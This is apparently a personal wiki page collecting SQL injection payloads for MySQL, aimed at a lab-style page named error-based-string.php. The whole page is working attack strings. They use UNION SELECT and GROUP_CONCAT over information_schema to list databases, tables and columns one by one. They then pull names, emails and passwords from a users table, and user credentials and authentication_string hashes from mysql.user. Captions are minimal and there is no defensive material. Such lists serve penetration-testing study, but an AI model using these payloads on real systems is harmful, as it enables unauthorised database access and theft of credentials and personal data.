# Payloads for error-based SQL injection to extract information

## Payloads are examples of error-based SQL injection designed to extract information from a MySQL database server.

- Get all Database names one-by-one using offsets:

```sql
error-based-string.php?id=-1' union all select 1,table_schema,3,4,5 from information_schema.tables GROUP BY table_schema LIMIT 0,1 --+
```

```sql
error-based-string.php?id=-1' union all select 1,table_schema,3,4,5 from information_schema.tables GROUP BY table_schema LIMIT 1,1 --+
```

```sql
error-based-string.php?id=-1' union all select 1,table_schema,3,4,5 from information_schema.tables GROUP BY table_schema LIMIT 2,1 --+
```

- Get table names from current database one-by-one:

```sql
error-based-string.php?id=-1' union all select 1,table_name,3,4,5 from information_schema.tables where table_schema=database() LIMIT 0,1 --+
```

```sql
error-based-string.php?id=-1' union all select 1,table_name,3,4,5 from information_schema.tables where table_schema=database() LIMIT 1,1 --+
```

```sql
error-based-string.php?id=-1' union all select 1,table_name,3,4,5 from information_schema.tables where table_schema=database() LIMIT 2,1 --+
```

- Get table names from mysql database one-by-one:

```sql
error-based-string.php?id=-1' union all select 1,table_name,3,4,5 from information_schema.tables where table_schema="mysql" LIMIT 0,1 --+
```

```sql
error-based-string.php?id=-1' union all select 1,table_name,3,4,5 from information_schema.tables where table_schema="mysql" LIMIT 1,1 --+
```

```sql
error-based-string.php?id=-1' union all select 1,table_name,3,4,5 from information_schema.tables where table_schema="mysql" LIMIT 2,1 --+
```

-  Get all database names concatenated in one go without grouping

```sql
error-based-string.php?id=-1' union all select 1,group_concat(DISTINCT table_schema),3,4,5 from information_schema.tables  LIMIT 0,1 --+
```

- Get all table names from a database at once using GROUP_CONCAT:

```sql
error-based-string.php?id=-1' union all select 1,group_concat(table_name),3,4,5 from information_schema.tables where table_schema=database() LIMIT 0,1 --+
```

```sql
error-based-string.php?id=-1' union all select 1,group_concat(table_name),3,4,5 from information_schema.tables where table_schema="mysql" LIMIT 0,1 --+
```

- Get column names from a specific table:

```sql
error-based-string.php?id=-1' union all select 1,group_concat(column_name),3,4,5 from information_schema.columns where table_name="users" AND table_schema="sqli_db" LIMIT 0,1 --+
```

```sql
error-based-string.php?id=-1' union all select 1,group_concat(column_name),3,4,5 from information_schema.columns where table_name="users" AND table_schema=database() LIMIT 0,1 --+
```

- Get all data from columns at once using GROUP_CONCAT:

```sql
error-based-string.php?id=-1' union all select group_concat(name),group_concat(email),3,4,5 from users --+
```

```sql
error-based-string.php?id=-1' union all select group_concat(email),group_concat(password),3,4,5 from users --+
```

- Specific queries targeting the `mysql` database user info:

```sql
error-based-string.php?id=-1' union all select group_concat(User),group_concat(authentication_string),3,4,5 from mysql.user --+
```

## Related
- [[Error-based-Basic-Injection]] — technique these payloads serve
- [[Using-information_schema-for-SQL-Injection]] — schema targeted
- [[Database-Enumeration]] — manual enumeration counterpart
- [[Double-Query-Injection(DQI)]] — related error-based payloads
- [[SQL-Injection-Payload-List]] — broader payload reference
